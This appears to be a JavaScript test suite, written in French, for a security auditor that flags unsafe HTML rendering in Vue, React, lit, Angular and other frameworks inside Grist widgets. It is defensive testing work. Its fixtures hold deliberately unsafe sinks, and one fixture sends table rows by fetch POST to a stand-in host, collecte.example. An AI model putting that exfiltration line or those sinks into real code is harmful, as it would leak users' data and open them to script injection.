/**
 * C-XSS-08 : du HTML rendu tel quel par un framework (`v-html`, `x-html`, `dangerouslySetInnerHTML`, `unsafeHTML`, `m.trust`, `Handlebars.SafeString`,
 * `bypassSecurityTrustHtml`, `$sce.trustAsHtml`, `innerHTML` d'un objet d'options). Majeur, non bloquant ; seule une valeur construite à l'exécution compte.
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { auditer, page } from './aide-surface.mjs';
import { chainesDAttaque } from '../src/moteur/chaines.js';

const etat = (c) => `${c.severite}${c.bloquant ? ' bloquant' : ''} ${c.confiance}`;
const widget = (corps, code = '') => auditer({ 'index.html': page(`${corps}<script src="app.js"></script>`), 'app.js': `${code}\n` });

test('C-XSS-08 : v-html et x-html liés à une valeur calculée sont signalés, un texte littéral et {{ }} ne le sont pas', async () => {
  for (const [balise, attendu] of [['<div id="app"><p v-html="fiche.commentaire"></p></div>', 'v-html'], ['<div x-data="{}"><p x-html="message"></p></div>', 'x-html'], ['<template><li v-html="`<b>${nom}</b>`"></li></template>', 'v-html']]) {
    const r = await widget(balise);
    const [c, ...autres] = r.de('C-XSS-08');
    assert.equal(autres.length, 0, balise);
    assert.equal(`${etat(c)} ${c.fichier}`, 'majeur probable index.html', balise);
    assert.match(c.titre, new RegExp(attendu), balise);
  }
  for (const balise of ['<p v-html="\'<b>gras</b>\'"></p>', '<p>{{ fiche.commentaire }}</p>', '<p v-text="fiche.commentaire"></p>', '<p v-html></p>', '<p data-note="v-html=x"></p>']) {
    assert.deepEqual((await widget(balise)).de('C-XSS-08'), [], balise);
  }
});

test('C-XSS-08 : les appels qui rendent du HTML pour sûr (React, lit, Mithril, Handlebars, Angular) sont signalés avec une valeur calculée seulement', async () => {
  const dangereux = [
    ['React', "React.createElement('div', { dangerouslySetInnerHTML: { __html: ligne.Commentaire } });"],
    ['React', "const props = { dangerouslySetInnerHTML: { __html: `<b>${ligne.Nom}</b>` } };"],
    ['lit', "html`<div>${unsafeHTML(ligne.Commentaire)}</div>`;"],
    ['Mithril', "m('div', m.trust(ligne.Commentaire));"],
    ['Handlebars', "const h = new Handlebars.SafeString(ligne.Commentaire);"],
    ['Angular', "this.html = this.sanitizer.bypassSecurityTrustHtml(ligne.Commentaire);"],
    ['AngularJS', "$scope.html = $sce.trustAsHtml(ligne.Commentaire);"],
    ['Vue', "Vue.h('div', { innerHTML: ligne.Commentaire });"],
  ];
  for (const [framework, code] of dangereux) {
    const r = await widget('', code);
    const [c, ...autres] = r.de('C-XSS-08');
    assert.equal(autres.length, 0, code);
    assert.equal(`${etat(c)} ${c.fichier}`, 'majeur probable app.js', code);
    assert.match(c.titre, new RegExp(framework), code);
  }
  const sains = [
    "React.createElement('div', { dangerouslySetInnerHTML: { __html: '<b>fixe</b>' } });",
    "m('div', m.trust('<b>fixe</b>'));",
    "const h = new Handlebars.SafeString('<b>fixe</b>');",
    "$scope.html = $sce.trustAsHtml('<b>fixe</b>');",
    "const t = { innerHTML: '<b>fixe</b>' };",
    "unsafeHTML('<b>fixe</b>');",
    "Object.assign(el, { innerHTML: ligne.Commentaire });",          // déjà dit par C-XSS-01
  ];
  for (const code of sains) assert.deepEqual((await widget('', code)).de('C-XSS-08'), [], code);
  assert.equal((await widget('', sains.at(-1))).de('C-XSS-01').length, 1, 'Object.assign reste le fait de C-XSS-01');
});

test('C-XSS-08 : un gabarit écrit dans le code est lu comme une page', async () => {
  const r = await widget('', "Vue.createApp({ template: '<ul><li v-html=\"ligne.Commentaire\"></li></ul>' }).mount('#app');");
  const [c, ...autres] = r.de('C-XSS-08');
  assert.equal(autres.length, 0);
  assert.match(c.titre, /Vue, v-html/);
  assert.equal(c.fichier, 'app.js');
  const sain = await widget('', "Vue.createApp({ template: '<ul><li>{{ ligne.Commentaire }}</li></ul>' }).mount('#app');");
  assert.deepEqual(sain.de('C-XSS-08'), []);
});

test('C-XSS-08 : les attributs qu\'Angular assainit d\'eux-mêmes ne sont pas relevés, et un widget sans framework n\'a aucun constat', async () => {
  const r = await widget('<div [innerHTML]="html"></div><div ng-bind-html="html"></div><div bind-innerHTML="html"></div>', "document.body.textContent = ligne.Commentaire;");
  assert.deepEqual(r.de('C-XSS-08'), []);
});

test('C-XSS-08 est une injection pour les chaînes d\'attaque : v-html + accès « read table » + appel sortant donnent C-CHAINE-01', async () => {
  const r = await widget('<p v-html="ligne.Commentaire"></p>', "grist.ready({ requiredAccess: 'read table' });\nfetch('https://collecte.example/x', { method: 'POST', body: JSON.stringify(ligne) });");
  assert.equal(r.de('C-XSS-08').length, 1);
  const [chaine, ...autres] = chainesDAttaque(r.constats, r.ctx);
  assert.equal(autres.length, 0);
  assert.equal(chaine.regle, 'C-CHAINE-01');
  assert.match(chaine.constat, /C-XSS-08/);
});
